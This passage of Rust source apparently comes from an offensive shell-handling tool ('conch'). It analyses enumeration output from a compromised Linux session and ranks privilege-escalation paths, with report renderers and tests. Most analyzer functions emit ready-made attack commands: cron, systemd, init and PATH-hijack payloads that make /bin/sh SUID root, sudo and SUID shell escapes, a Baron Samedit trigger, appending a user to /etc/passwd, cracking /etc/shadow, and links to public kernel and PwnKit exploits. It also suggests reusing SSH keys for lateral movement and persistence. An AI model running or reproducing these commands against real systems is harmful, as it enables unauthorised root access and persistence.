            "/etc/systemd/system" => b.cand(
                "writable",
                "/etc/systemd/system is writable",
                ev,
                "printf '[Service]\\nType=oneshot\\nExecStart=/bin/chmod +s /bin/sh\\n[Install]\\nWantedBy=multi-user.target\\n' > /etc/systemd/system/pwn.service",
                "A unit file in a writable systemd directory can run as root on the next boot or when an administrator enables/starts it (needs a root action to trigger).",
                "low",
                format!("{HACKTRICKS}#writable-systemd"),
            ),
            "/etc/init.d" => b.cand(
                "writable",
                "/etc/init.d is writable",
                ev,
                "printf '#!/bin/sh\\nchmod +s /bin/sh\\n' > /etc/init.d/pwn && chmod +x /etc/init.d/pwn",
                "An init script placed here runs as root at boot if it is linked into the runlevel (needs a root action: update-rc.d / reboot).",
                "low",
                HACKTRICKS,
            ),
            "/etc/hosts" => b.cand(
                "writable",
                "/etc/hosts is writable",
                ev,
                "ls -la /etc/hosts",
                "Not an escalation by itself: can redirect name resolution for root-run tools (poison a hostname root fetches from).",
                "low",
                HACKTRICKS,
            ),
            "/tmp" | "/var/tmp" | "/dev/shm" | "/opt" | "/etc" => {
                // World-writable scratch dirs and the /etc directory itself: context only.
            }
            _ => {
                if let Some(rest) = p.strip_prefix("/etc/cron.d/") {
                    let _ = rest;
                    b.cand(
                        "writable",
                        format!("Cron file {p} is writable"),
                        ev,
                        format!("echo '* * * * * root chmod +s /bin/sh' >> {p}"),
                        "Append a root job to a cron file that runs every minute; /bin/sh becomes SUID root within a minute.",
                        "high",
                        format!("{HACKTRICKS}#cron-jobs"),
                    );
                } else if p.starts_with("/etc/cron.daily/")
                    || p.starts_with("/etc/cron.hourly/")
                    || p.starts_with("/etc/cron.weekly/")
                    || p.starts_with("/etc/cron.monthly/")
                {
                    b.cand(
                        "writable",
                        format!("Cron script {p} is writable"),
                        ev,
                        format!("echo 'chmod +s /bin/sh' >> {p}"),
                        "This script is executed by root on a schedule: append a command to make /bin/sh SUID root.",
                        "high",
                        format!("{HACKTRICKS}#cron-jobs"),
                    );
                } else if p.starts_with("/etc/profile.d/") || p.starts_with("/etc/zsh/") {
                    b.cand(
                        "writable",
                        format!("Shell startup file {p} is writable"),
                        ev,
                        profile_cmd,
                        "Sourced by root's login/interactive shells: append a command to make /bin/sh SUID root.",
                        "medium",
                        format!("{HACKTRICKS}#writable-profile"),
                    );
                } else if p.starts_with("/etc/systemd/system/") || p.starts_with("/etc/init.d/") {
                    b.cand(
                        "writable",
                        format!("Service file {p} is writable"),
                        ev,
                        format!("echo 'chmod +s /bin/sh' >> {p}"),
                        "A root-run unit/init script: append a command that runs as root on the next start or boot.",
                        "low",
                        HACKTRICKS,
                    );
                } else if generic < 8 && (p.starts_with("/etc/") || !is_dir) {
                    generic += 1;
                    b.cand(
                        "writable",
                        format!("Writable file: {p}"),
                        ev,
                        format!("ls -la {p}"),
                        "Writable by this user: decide whether any root service consumes it (config, library preload, startup script, cron script).",
                        "low",
                        HACKTRICKS,
                    );
                }
            }
        }
    }
}

fn analyze_pkexec(report: &EnumReport, b: &mut Builder) {
    let s = &report.summary;
    if !s.pkexec {
        return;
    }
    let ver = report
        .checks
        .iter()
        .find(|c| c.id == "pkexec")
        .and_then(|c| parse_polkit_version(&c.output));
    let (conf, detail) = match ver {
        Some(v) if ((0, 105, 0)..(0, 121, 0)).contains(&v) => (
            "high",
            format!(
                "pkexec reports polkit {}.{}.{} — inside the PwnKit vulnerable range (0.105 – 0.120).",
                v.0, v.1, v.2
            ),
        ),
        Some(v) => (
            "low",
            format!(
                "pkexec reports version {}.{}.{} — outside the 0.105 – 0.120 PwnKit range (distro backports can differ).",
                v.0, v.1, v.2
            ),
        ),
        None => (
            "medium",
            "pkexec is present but its version was not readable: polkit 0.105 – 0.120 (before 0.121) are vulnerable to PwnKit."
                .to_string(),
        ),
    };
    let evidence = match ver {
        Some(v) => format!("pkexec present (polkit {}.{}.{})", v.0, v.1, v.2),
        None => "pkexec present (version unknown)".to_string(),
    };
    b.cand(
        "pkexec",
        "pkexec is present — check PwnKit (CVE-2021-4034)",
        evidence,
        "pkexec --version 2>/dev/null | head -n 1",
        format!("{detail} pkexec is SUID root; run a public PwnKit PoC (e.g. berdav/CVE-2021-4034) to get root. `pkexec /bin/sh` also works if a polkit agent is running and you can authenticate."),
        conf,
        "https://nvd.nist.gov/vuln/detail/CVE-2021-4034",
    );
}

#[allow(clippy::too_many_arguments)]
fn push_hint(
    b: &mut Builder,
    name: &str,
    cve: &str,
    kernel: &str,
    detail: &str,
    confidence: &str,
    reference: &str,
    poc: &str,
) {
    b.hints.push(KernelHint {
        name: name.to_string(),
        cve: cve.to_string(),
        kernel: kernel.to_string(),
        detail: detail.to_string(),
        confidence: confidence.to_string(),
        reference: reference.to_string(),
    });
    b.cand(
        "kernel",
        format!("{name} ({cve}) kernel hint"),
        format!("kernel {kernel}"),
        format!("uname -r; # {name} ({cve}) PoC: {poc}"),
        detail,
        confidence,
        reference,
    );
}

fn analyze_kernel(s: &Summary, b: &mut Builder) {
    let k = s.kernel.trim();
    let (ma, mi, pa) = match parse_kernel_version(k) {
        Some(v) => v,
        None => {
            if !k.is_empty() {
                b.note(format!(
                    "Kernel '{k}' could not be parsed for version hints."
                ));
            }
            return;
        }
    };
    let os_l = s.os_name.to_ascii_lowercase();
    let before = b.hints.len();

    // DirtyPipe: Linux 5.8 – 5.16.10 (fixed in 5.16.11, 5.15.25, 5.10.102).
    let dirtypipe = ma == 5
        && match mi {
            8 | 9 => true,
            10 => pa < 102,
            11..=14 => true,
            15 => pa < 25,
            16 => pa < 11,
            _ => false,
        };
    if dirtypipe {
        let detail = format!(
            "Kernel {k} falls inside the DirtyPipe range (CVE-2022-0847: Linux 5.8 – 5.16.10; fixed in 5.16.11, 5.15.25 and 5.10.102). Distro backports can differ — confirm the exact build before relying on it."
        );
        push_hint(
            b,
            "DirtyPipe",
            "CVE-2022-0847",
            k,
            &detail,
            "low",
            "https://nvd.nist.gov/vuln/detail/CVE-2022-0847",
            "https://github.com/Arinerron/CVE-2022-0847-DirtyPipe-Exploit",
        );
    }

    // DirtyCow: kernels before 4.8.3 (fixed in 4.8.3, 4.7.9, 4.4.26).
    if ma >= 2 && (ma < 4 || (ma == 4 && (mi < 8 || (mi == 8 && pa < 3)))) {
        let detail = format!(
            "Kernel {k} predates the DirtyCow fix (CVE-2016-5195; fixed in 4.8.3, 4.7.9 and 4.4.26). Long-standing, very reliable public exploits exist — confirm the build is unpatched."
        );
        push_hint(
            b,
            "DirtyCow",
            "CVE-2016-5195",
            k,
            &detail,
            "low",
            "https://nvd.nist.gov/vuln/detail/CVE-2016-5195",
            "https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs",
        );
    }

    // OverlayFS (generic): CVE-2023-0386, fixed in 6.2.
    if (ma == 5 && mi >= 11) || (ma == 6 && mi < 2) {
        let detail = format!(
            "Kernel {k} is in the range reported for OverlayFS CVE-2023-0386 (fixed in 6.2; needs unprivileged user namespaces). Check with `unshare -Ur true`; distro backports may already be patched."
        );
        push_hint(
            b,
            "OverlayFS",
            "CVE-2023-0386",
            k,
            &detail,
            "low",
            "https://nvd.nist.gov/vuln/detail/CVE-2023-0386",
            "https://github.com/xkaneiki/CVE-2023-0386",
        );
    }

    // OverlayFS (Ubuntu-specific): CVE-2021-3493.
    if os_l.contains("ubuntu") && (ma == 4 || (ma == 5 && mi <= 11)) {
        let detail = format!(
            "Ubuntu kernel {k}: the Ubuntu-specific OverlayFS flaw CVE-2021-3493 affects Ubuntu 20.04/20.10/21.04 kernels before 5.11.0-46.51 (and older releases). Check the exact Ubuntu kernel ABI with `uname -v`."
        );
        push_hint(
            b,
            "OverlayFS (Ubuntu)",
            "CVE-2021-3493",
            k,
            &detail,
            "low",
            "https://nvd.nist.gov/vuln/detail/CVE-2021-3493",
            "https://github.com/briskets/CVE-2021-3493",
        );
    }

    if b.hints.len() == before {
        b.note(format!(
            "Kernel {k}: no built-in version-based hints matched (that does not mean the kernel is patched)."
        ));
    }
    b.note("Kernel hints are version-range heuristics only — confirm the exact build (uname -v, distro changelog) before running an exploit.");

    // Baron Samedit is a sudo (userspace) flaw, listed here because it is version-driven too.
    if let Some(v) = parse_sudo_version(&s.sudo_version) {
        if baron_samedit_range(v) {
            b.cand(
                "sudo",
                format!("sudo {} may be vulnerable to Baron Samedit (CVE-2021-3156)", s.sudo_version),
                format!("sudo -V reports Sudo version {}", s.sudo_version),
                "sudoedit -s '\\' $(python3 -c 'print(\"A\"*0x1000)')",
                format!("sudo {} is inside the Baron Samedit range (1.8.2 – 1.8.31p2, 1.9.0 – 1.9.5p1): a heap overflow in sudoedit lets any user become root. Run a public exploit (e.g. blasty/CVE-2021-3156) — distro backports may already be patched.", s.sudo_version),
                "medium",
                "https://nvd.nist.gov/vuln/detail/CVE-2021-3156",
            );
        } else {
            b.note(format!(
                "sudo {} is outside the Baron Samedit (CVE-2021-3156) version range.",
                s.sudo_version
            ));
        }
    }
}

fn analyze_cron(s: &Summary, b: &mut Builder) {
    let mut count = 0;
    for e in &s.cron_entries {
        if e.starts_with("writable:") {
            continue; // covered by analyze_writable
        }
        let looks_like_job = e.contains('*') || e.starts_with('@');
        if !looks_like_job {
            continue;
        }
        if count >= 8 {
            break;
        }
        count += 1;
        let short: String = e.chars().take(70).collect();
        let script = e.split_whitespace().find(|t| t.starts_with('/'));
        let command = match script {
            Some(p) => format!("ls -la {p}"),
            None => "cat /etc/crontab /etc/cron.d/* 2>/dev/null".to_string(),
        };
        b.cand(
            "cron",
            format!("Cron job: {short}"),
            e.clone(),
            command,
            "Runs as root on a schedule: check that the referenced script and its directory are not writable by the user; a wildcard argument may also allow option injection (e.g. tar --checkpoint).",
            "low",
            format!("{HACKTRICKS}#cron-jobs"),
        );
    }
}

fn analyze_path(report: &EnumReport, b: &mut Builder) {
    let sec = report
        .checks
        .iter()
        .find(|c| c.id == "environment")
        .map(|c| sections(&c.output))
        .unwrap_or_default();
    let mut seen_dirs: Vec<String> = Vec::new();
    for l in section_lines(&sec, "path_check") {
        if l == "DOT_IN_PATH" {
            b.cand(
                "path",
                ". (dot) is in PATH",
                "PATH contains '.'",
                "printf '#!/bin/sh\\nchmod +s /bin/sh\\n' > ./ls && chmod +x ./ls",
                "If root runs a command from a directory where '.' is in PATH (or a cron job cd's there first), the file in the current directory runs as root.",
                "medium",
                format!("{HACKTRICKS}#path-hijacking"),
            );
        } else if let Some(d) = l.strip_prefix("WRITABLE_PATH ") {
            let d = d.trim().trim_end_matches('/');
            if d.is_empty() || seen_dirs.iter().any(|x| x == d) {
                continue;
            }
            seen_dirs.push(d.to_string());
            b.cand(
                "path",
                format!("Writable directory in PATH: {d}"),
                format!("{d} is writable and listed in PATH"),
                format!("printf '#!/bin/sh\\nchmod +s /bin/sh\\n' > {d}/<cmd> && chmod +x {d}/<cmd>"),
                "Place an executable named after a command root runs without an absolute path (cron jobs, maintenance scripts, sudo rules that call bare names). Replace <cmd> with that command name.",
                "medium",
                format!("{HACKTRICKS}#path-hijacking"),
            );
        }
    }
}

fn analyze_credentials(s: &Summary, b: &mut Builder) {
    let user = if s.user.is_empty() {
        "the shell user"
    } else {
        &s.user
    };
    if s.readable_shadow {
        b.cand(
            "credentials",
            "Readable /etc/shadow",
            format!("/etc/shadow is readable by {user}"),
            "cat /etc/shadow | grep '^root:'; # crack with: hashcat -m 1800 <hash> wordlist  (or john)",
            "Root's password hash is readable: crack it offline (hashcat -m 1800 / john) or combine /etc/passwd + /etc/shadow with unshadow for every account.",
            "high",
            format!("{HACKTRICKS}#readable-etc-shadow"),
        );
    }
    if !s.ssh_keys.is_empty() {
        let first = s.ssh_keys.first().cloned().unwrap_or_default();
        b.cand(
            "credentials",
            "SSH private key(s) readable",
            s.ssh_keys.join(", "),
            format!("ssh-keygen -y -f {first} >/dev/null && echo 'key is usable without a passphrase'"),
            "Private key material is readable by the shell user: reuse it for lateral movement to other hosts, and append its .pub to authorized_keys for persistence.",
            "low",
            format!("{HACKTRICKS}#ssh-keys"),
        );
    }
    if !s.history_hits.is_empty() {
        let mut ev = s
            .history_hits
            .iter()
            .take(3)
            .cloned()
            .collect::<Vec<_>>()
            .join(" | ");
        if ev.chars().count() > 220 {
            ev = ev.chars().take(220).collect();
        }
        b.cand(
            "history",
            "Shell history leaks interesting commands",
            ev,
            "cat ~/.bash_history | grep -Ei 'pass|sudo|ssh|token' | tail -n 40",
            "History often contains passwords, tokens or earlier escalation steps — read it before brute-forcing anything.",
            "low",
            format!("{HACKTRICKS}#shell-history"),
        );
    }
}

// ---------------------------------------------------------------------------------------------
// Human-readable renderers
// ---------------------------------------------------------------------------------------------

fn md_cell(s: &str) -> String {
    s.replace('|', "\\|").replace(['\r', '\n'], " ")
}

fn join_or_dash(items: &[String], sep: &str) -> String {
    if items.is_empty() {
        "—".to_string()
    } else {
        items.join(sep)
    }
}

fn confidence_badge(c: &str) -> &'static str {
    match c {
        "high" => "HIGH",
        "medium" => "MEDIUM",
        _ => "LOW",
    }
}

/// Render a Markdown session report: metadata, findings, ranked candidates, kernel hints, notes
/// and the transcript tail.
pub fn render_report(
    info: &SessionInfo,
    report: &EnumReport,
    analysis: &Analysis,
    transcript: &str,
) -> String {
    let mut out = String::new();
    let id = if info.id.is_empty() {
        &report.session
    } else {
        &info.id
    };
    out.push_str(&format!("# conch session report — {id}\n\n"));
    out.push_str(&format!(
        "_Generated {} by conch {}_\n\n",
        format_utc(analysis.generated_at),
        crate::version::VERSION
    ));

    // ---------------------------------------------------------------- metadata
    out.push_str("## Session\n\n| Field | Value |\n| --- | --- |\n");
    let meta: [(&str, String); 15] = [
        ("Session", format!("`{id}`")),
        ("Peer", md_cell(&info.peer)),
        ("Listener", md_cell(&info.listener)),
        ("OS", md_cell(&info.os)),
        ("User", md_cell(&info.user)),
        ("Host", md_cell(&info.host)),
        ("CWD", md_cell(&info.cwd)),
        (
            "Shell",
            format!(
                "{} (tty={}, upgraded={})",
                info.shell, info.tty, info.upgraded
            ),
        ),
        ("Connected", format_utc(info.connected_at)),
        ("Last activity", format_utc(info.last_activity)),
        (
            "Bytes rx / tx",
            format!("{} / {}", info.bytes_rx, info.bytes_tx),
        ),
        ("Commands", info.commands.to_string()),
        (
            "Enumeration",
            format!(
                "{} checks at {}",
                report.checks.len(),
                format_utc(report.generated_at)
            ),
        ),
        (
            "Candidates",
            format!(
                "{} ({} high, {} medium, {} low)",
                analysis.candidates.len(),
                count_conf(analysis, "high"),
                count_conf(analysis, "medium"),
                count_conf(analysis, "low")
            ),
        ),
        ("Kernel hints", analysis.kernel_hints.len().to_string()),
    ];
    for (k, v) in meta {
        out.push_str(&format!("| {k} | {} |\n", md_cell(&v)));
    }
    out.push('\n');

    // ---------------------------------------------------------------- findings
    let s = &report.summary;
    out.push_str("## Findings\n\n| Fact | Value |\n| --- | --- |\n");
    let rows: Vec<(&str, String)> = vec![
        (
            "User / UID",
            format!("{} / {}", or_dash(&s.user), or_dash(&s.uid)),
        ),
        ("Groups", join_or_dash(&s.groups, ", ")),
        ("Hostname", or_dash(&s.hostname)),
        ("OS", or_dash(&s.os_name)),
        ("Kernel", or_dash(&s.kernel)),
        ("sudo version", or_dash(&s.sudo_version)),
        ("sudo rules", join_or_dash(&s.sudo_rules, "; ")),
        ("SUID binaries", join_or_dash(&s.suid_bins, ", ")),
        ("SGID binaries", join_or_dash(&s.sgid_bins, ", ")),
        ("File capabilities", join_or_dash(&s.cap_bins, "; ")),
        ("Cron entries", join_or_dash(&s.cron_entries, "; ")),
        ("Writable files", join_or_dash(&s.writable_files, ", ")),
        (
            "Readable /etc/shadow",
            if s.readable_shadow {
                "yes".into()
            } else {
                "no".into()
            },
        ),
        (
            "docker / lxd / disk group",
            format!(
                "{} / {} / {}",
                yesno(s.docker_group),
                yesno(s.lxd_group),
                yesno(s.disk_group)
            ),
        ),
        ("pkexec", yesno(s.pkexec).to_string()),
        ("PATH", or_dash(&s.path_env)),
        ("SSH keys", join_or_dash(&s.ssh_keys, ", ")),
        ("History hits", join_or_dash(&s.history_hits, " | ")),
    ];
    for (k, v) in rows {
        out.push_str(&format!("| {k} | {} |\n", md_cell(&v)));
    }
    out.push('\n');

    out.push_str("### Enumeration checks\n\n| Check | Status | Duration |\n| --- | --- | --- |\n");
    for c in &report.checks {
        out.push_str(&format!(
            "| {} (`{}`) | {} | {} ms |\n",
            md_cell(&c.title),
            md_cell(&c.id),
            md_cell(&c.status),
            c.duration_ms
        ));
    }
    out.push('\n');

    // ---------------------------------------------------------------- candidates
    out.push_str(&format!(
        "## Ranked privilege-escalation candidates ({})\n\n",
        analysis.candidates.len()
    ));
    if analysis.candidates.is_empty() {
        out.push_str("_No candidate matched the built-in knowledge base._\n\n");
    } else {
        out.push_str(
            "| # | Confidence | Vector | Title | Command |\n| --- | --- | --- | --- | --- |\n",
        );
        for (i, c) in analysis.candidates.iter().enumerate() {
            out.push_str(&format!(
                "| {} | {} | {} | {} | `{}` |\n",
                i + 1,
                confidence_badge(&c.confidence),
                md_cell(&c.vector),
                md_cell(&c.title),
                md_cell(&c.command),
            ));
        }
        out.push('\n');
        out.push_str("### Candidate details\n\n");
        for (i, c) in analysis.candidates.iter().enumerate() {
            out.push_str(&format!(
                "#### {}. [{}] {} (`{}`)\n\n",
                i + 1,
                confidence_badge(&c.confidence),
                c.title,
                c.vector
            ));
            out.push_str(&format!("- **Evidence:** {}\n", md_cell(&c.evidence)));
            out.push_str("- **Command:**\n\n```sh\n");
            out.push_str(&c.command.replace("\r\n", "\n"));
            if !c.command.ends_with('\n') {
                out.push('\n');
            }
            out.push_str("```\n\n");
            out.push_str(&format!("- **Why:** {}\n", c.why));
            if !c.reference.is_empty() {
                out.push_str(&format!("- **Reference:** <{}>\n", c.reference));
            }
            out.push('\n');
        }
    }

    // ---------------------------------------------------------------- kernel hints
    out.push_str("## Kernel hints\n\n");
    if analysis.kernel_hints.is_empty() {
        out.push_str("_No version-based kernel hint matched._\n\n");
    } else {
        for h in &analysis.kernel_hints {
            out.push_str(&format!(
                "- **{} ({})** — {} — {}\n",
                h.name, h.cve, h.detail, h.reference
            ));
        }
        out.push('\n');
    }

    // ---------------------------------------------------------------- notes
    out.push_str("## Notes\n\n");
    if analysis.notes.is_empty() {
        out.push_str("_None._\n\n");
    } else {
        for n in &analysis.notes {
            out.push_str(&format!("- {n}\n"));
        }
        out.push('\n');
    }

    // ---------------------------------------------------------------- transcript tail
    out.push_str("## Transcript tail\n\n");
    let tail = transcript_tail(transcript, 80, 6000);
    if tail.trim().is_empty() {
        out.push_str("_Transcript is empty._\n");
    } else {
        let fence = if tail.contains("```") { "````" } else { "```" };
        out.push_str(&format!("{fence}text\n{tail}\n{fence}\n"));
    }
    out
}

fn or_dash(s: &str) -> String {
    if s.trim().is_empty() {
        "—".to_string()
    } else {
        s.trim().to_string()
    }
}

fn yesno(b: bool) -> &'static str {
    if b {
        "yes"
    } else {
        "no"
    }
}

fn count_conf(a: &Analysis, conf: &str) -> usize {
    a.candidates.iter().filter(|c| c.confidence == conf).count()
}

/// Last `max_lines` lines of `text`, capped at `max_chars` characters.
pub fn transcript_tail(text: &str, max_lines: usize, max_chars: usize) -> String {
    let lines: Vec<&str> = text.lines().collect();
    let start = lines.len().saturating_sub(max_lines);
    let mut out = lines[start..].join("\n");
    if out.chars().count() > max_chars {
        let skip = out.chars().count() - max_chars;
        out = out.chars().skip(skip).collect();
    }
    out
}

/// Human-readable summary of an [`EnumReport`] for the CLI (non-JSON mode).
pub fn render_enum_human(report: &EnumReport) -> String {
    let s = &report.summary;
    let mut out = String::new();
    let ok = report.checks.iter().filter(|c| c.status == "ok").count();
    let to = report
        .checks
        .iter()
        .filter(|c| c.status == "timeout")
        .count();
    let er = report.checks.iter().filter(|c| c.status == "error").count();
    let total_ms: u64 = report.checks.iter().map(|c| c.duration_ms).sum();
    out.push_str(&format!(
        "Enumeration for {} — {} checks ({} ok, {} timeout, {} error) in {} ms\n\n",
        report.session,
        report.checks.len(),
        ok,
        to,
        er,
        total_ms
    ));
    out.push_str(&format!(
        "  user       : {} (uid {})\n",
        or_dash(&s.user),
        or_dash(&s.uid)
    ));
    out.push_str(&format!(
        "  groups     : {}\n",
        join_or_dash(&s.groups, ", ")
    ));
    out.push_str(&format!(
        "  host / os  : {} / {}\n",
        or_dash(&s.hostname),
        or_dash(&s.os_name)
    ));
    out.push_str(&format!("  kernel     : {}\n", or_dash(&s.kernel)));
    out.push_str(&format!(
        "  sudo       : version {} — {} rule(s)\n",
        or_dash(&s.sudo_version),
        s.sudo_rules.len()
    ));
    for r in &s.sudo_rules {
        out.push_str(&format!("               {r}\n"));
    }
    out.push_str(&format!(
        "  suid ({})   : {}\n",
        s.suid_bins.len(),
        join_or_dash(&s.suid_bins, ", ")
    ));
    out.push_str(&format!(
        "  sgid ({})   : {}\n",
        s.sgid_bins.len(),
        join_or_dash(&s.sgid_bins, ", ")
    ));
    out.push_str(&format!(
        "  caps ({})   : {}\n",
        s.cap_bins.len(),
        join_or_dash(&s.cap_bins, "; ")
    ));
    out.push_str(&format!(
        "  cron ({})   : {}\n",
        s.cron_entries.len(),
        join_or_dash(&s.cron_entries, " | ")
    ));
    out.push_str(&format!(
        "  writable   : {}\n",
        join_or_dash(&s.writable_files, ", ")
    ));
    out.push_str(&format!(
        "  shadow     : {}\n",
        if s.readable_shadow {
            "readable"
        } else {
            "not readable"
        }
    ));
    out.push_str(&format!(
        "  in groups  : docker={} lxd={} disk={} pkexec={}\n",
        yesno(s.docker_group),
        yesno(s.lxd_group),
        yesno(s.disk_group),
        yesno(s.pkexec)
    ));
    out.push_str(&format!("  PATH       : {}\n", or_dash(&s.path_env)));
    out.push_str(&format!(
        "  ssh keys   : {}\n",
        join_or_dash(&s.ssh_keys, ", ")
    ));
    out.push_str(&format!(
        "  history    : {}\n",
        join_or_dash(&s.history_hits, " | ")
    ));
    out.push_str("\n  checks:\n");
    for c in &report.checks {
        out.push_str(&format!(
            "    - {:<13} {:<8} {:>6} ms  {}\n",
            c.id, c.status, c.duration_ms, c.title
        ));
    }
    out
}

/// Human-readable rendering of an [`Analysis`] for the CLI (non-JSON mode).
pub fn render_analysis_human(analysis: &Analysis) -> String {
    let mut out = String::new();
    out.push_str(&format!(
        "Privilege-escalation analysis for {} — {} candidate(s) ({} high, {} medium, {} low)\n",
        analysis.session,
        analysis.candidates.len(),
        count_conf(analysis, "high"),
        count_conf(analysis, "medium"),
        count_conf(analysis, "low")
    ));
    for (i, c) in analysis.candidates.iter().enumerate() {
        out.push_str(&format!(
            "\n[{}] {}  {} — {}\n",
            i + 1,
            confidence_badge(&c.confidence),
            c.vector,
            c.title
        ));
        out.push_str(&format!("    evidence : {}\n", c.evidence));
        out.push_str(&format!("    command  : {}\n", c.command));
        out.push_str(&format!("    why      : {}\n", c.why));
        if !c.reference.is_empty() {
            out.push_str(&format!("    ref      : {}\n", c.reference));
        }
    }
    if !analysis.kernel_hints.is_empty() {
        out.push_str("\nKernel hints:\n");
        for h in &analysis.kernel_hints {
            out.push_str(&format!("  - {} ({}): {}\n", h.name, h.cve, h.detail));
        }
    }
    if !analysis.notes.is_empty() {
        out.push_str("\nNotes:\n");
        for n in &analysis.notes {
            out.push_str(&format!("  - {n}\n"));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn chk(id: &str, output: &str) -> CheckResult {
        CheckResult {
            id: id.into(),
            title: id.into(),
            status: "ok".into(),
            output: output.into(),
            duration_ms: 1,
        }
    }

    fn fixture_checks() -> Vec<CheckResult> {
        vec![
            chk(
                "identity",
                "=== id ===\nuid=1000(bob) gid=1000(bob) groups=1000(bob),27(sudo),999(docker)\n=== whoami ===\nbob\n=== groups ===\nbob sudo docker\n=== home ===\n/home/bob\n",
            ),
            chk(
                "system",
                "=== uname ===\nLinux box 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux\n=== kernel ===\n5.15.0-91-generic\n=== osrelease ===\nNAME=\"Ubuntu\"\nVERSION=\"22.04.3 LTS (Jammy Jellyfish)\"\nPRETTY_NAME=\"Ubuntu 22.04.3 LTS\"\n",
            ),
            chk(
                "sudo",
                "=== sudo_version ===\nSudo version 1.9.5p2\n=== sudo_list ===\nMatching Defaults entries for bob on box:\n    env_reset, mail_badpass\n\nUser bob may run the following commands on box:\n    (root) NOPASSWD: /usr/bin/vim\n=== sudoers_d ===\n%sudo ALL=(ALL:ALL) ALL\n",
            ),
            chk(
                "suid",
                "=== suid ===\n/usr/bin/find\n/usr/bin/passwd\n/usr/bin/sudo\n=== suid_extra ===\n/usr/bin/find\n=== sgid ===\n/usr/bin/wall\n",
            ),
            chk(
                "capabilities",
                "=== getcap ===\n/usr/bin/python3 cap_setuid=ep\n=== cap_self ===\n",
            ),
            chk(
                "writable",
                "=== writable_etc ===\nWRITABLE /etc/passwd\n=== writable_dirs ===\n=== writable_etc_files ===\n=== shadow_readable ===\nNO\n",
            ),
            chk(
                "environment",
                "=== env ===\nPATH=/usr/local/bin:/usr/bin:/bin\n=== path ===\n/usr/local/bin:/usr/bin:/bin\n=== path_check ===\nDOT_IN_PATH\n",
            ),
            chk(
                "pkexec",
                "=== pkexec_bin ===\n/usr/bin/pkexec\n=== pkexec_version ===\npkexec version 0.105\n",
            ),
        ]
    }

    fn fixture_report() -> EnumReport {
        parse_report("s1", "unix", fixture_checks())
    }

    #[test]
    fn summary_is_parsed_from_fixture_outputs() {
        let r = fixture_report();
        let s = &r.summary;
        assert_eq!(r.session, "s1");
        assert_eq!(r.os, "unix");
        assert!(r.generated_at > 0);
        assert_eq!(s.user, "bob");
        assert_eq!(s.uid, "1000");
        assert!(s.groups.contains(&"docker".to_string()));
        assert!(s.groups.contains(&"sudo".to_string()));
        assert_eq!(s.hostname, "box");
        assert_eq!(s.os_name, "Ubuntu 22.04.3 LTS");
        assert_eq!(s.kernel, "5.15.0-91-generic");
        assert_eq!(s.sudo_version, "1.9.5p2");
        assert_eq!(
            s.sudo_rules,
            vec!["(root) NOPASSWD: /usr/bin/vim".to_string()]
        );
        assert_eq!(
            s.suid_bins,
            vec!["/usr/bin/find", "/usr/bin/passwd", "/usr/bin/sudo"]
        );
        assert_eq!(s.sgid_bins, vec!["/usr/bin/wall"]);
        assert_eq!(s.cap_bins, vec!["/usr/bin/python3 cap_setuid=ep"]);
        assert_eq!(s.writable_files, vec!["/etc/passwd"]);
        assert!(!s.readable_shadow);
        assert!(s.docker_group && !s.lxd_group && !s.disk_group);
        assert!(s.pkexec);
        assert_eq!(s.path_env, "/usr/local/bin:/usr/bin:/bin");
    }

    #[test]
    fn analyze_ranks_the_fixture_candidates() {
        let r = fixture_report();
        let a = analyze(&r);
        assert_eq!(a.session, "s1");

        let find = |vector: &str, needle: &str| -> Candidate {
            a.candidates
                .iter()
                .find(|c| {
                    c.vector == vector && (c.title.contains(needle) || c.command.contains(needle))
                })
                .unwrap_or_else(|| panic!("missing candidate {vector}/{needle}"))
                .clone()
        };

        // sudo vim NOPASSWD
        let vim = find("sudo", "vim");
        assert_eq!(vim.confidence, "high");
        assert_eq!(vim.command, "sudo /usr/bin/vim -c ':!/bin/sh'");
        assert!(vim.evidence.contains("NOPASSWD: /usr/bin/vim"));
        assert_eq!(
            vim.reference,
            "https://gtfobins.github.io/gtfobins/vim/#sudo"
        );

        // SUID find
        let suid_find = find("suid", "/usr/bin/find");
        assert_eq!(suid_find.confidence, "high");
        assert_eq!(suid_find.title, "SUID find");
        assert_eq!(
            suid_find.command,
            "/usr/bin/find . -exec /bin/sh -p \\; -quit"
        );
        assert_eq!(
            suid_find.reference,
            "https://gtfobins.github.io/gtfobins/find/#suid"
        );
        // benign SUID binaries are not candidates
        assert!(!a
            .candidates
            .iter()
            .any(|c| c.title == "SUID passwd" || c.title == "SUID sudo"));

        // cap_setuid python3
        let cap = find("capabilities", "python3");
        assert_eq!(cap.confidence, "high");
        assert_eq!(cap.title, "cap_setuid on python3");
        assert!(cap
            .command
            .starts_with("/usr/bin/python3 -c 'import os; os.setuid(0);"));
        assert_eq!(
            cap.reference,
            "https://gtfobins.github.io/gtfobins/python/#capabilities"
        );

        // docker group
        let docker = find("groups", "docker");
        assert_eq!(docker.confidence, "high");
        assert!(docker.command.starts_with("docker run -v /:/mnt"));

        // writable /etc/passwd
        let passwd = find("writable", "/etc/passwd");
        assert_eq!(passwd.confidence, "high");
        assert!(passwd.command.contains(">> /etc/passwd && su pwn"));

        // kernel 5.15.0 -> DirtyPipe hint + candidate
        assert!(a
            .kernel_hints
            .iter()
            .any(|h| h.name == "DirtyPipe" && h.cve == "CVE-2022-0847"));
        assert!(a
            .kernel_hints
            .iter()
            .any(|h| h.name == "OverlayFS" && h.cve == "CVE-2023-0386"));
        let dp = find("kernel", "DirtyPipe");
        assert_eq!(dp.confidence, "low");
        assert!(dp.why.contains("5.8"));
        assert!(
            dp.why.contains("cautious") || dp.why.contains("confirm") || dp.why.contains("differ")
        );

        // pkexec 0.105 is inside the PwnKit range
        let pk = find("pkexec", "PwnKit");
        assert_eq!(pk.confidence, "high");
        assert!(pk.evidence.contains("0.105"));

        // dot in PATH
        assert!(a
            .candidates
            .iter()
            .any(|c| c.vector == "path" && c.title.contains("dot")));

        // sudo 1.9.5p2 is outside Baron Samedit -> note, no candidate
        assert!(a.notes.iter().any(|n| n.contains("Baron Samedit")));
        assert!(!a
            .candidates
            .iter()
            .any(|c| c.title.contains("Baron Samedit")));

        // Sorted: confidence order is non-decreasing, ranks ascending inside a confidence band.
        let order: Vec<u8> = a
            .candidates
            .iter()
            .map(|c| conf_order(&c.confidence))
            .collect();
        assert!(
            order.windows(2).all(|w| w[0] <= w[1]),
            "not sorted by confidence"
        );
        for pair in a.candidates.windows(2) {
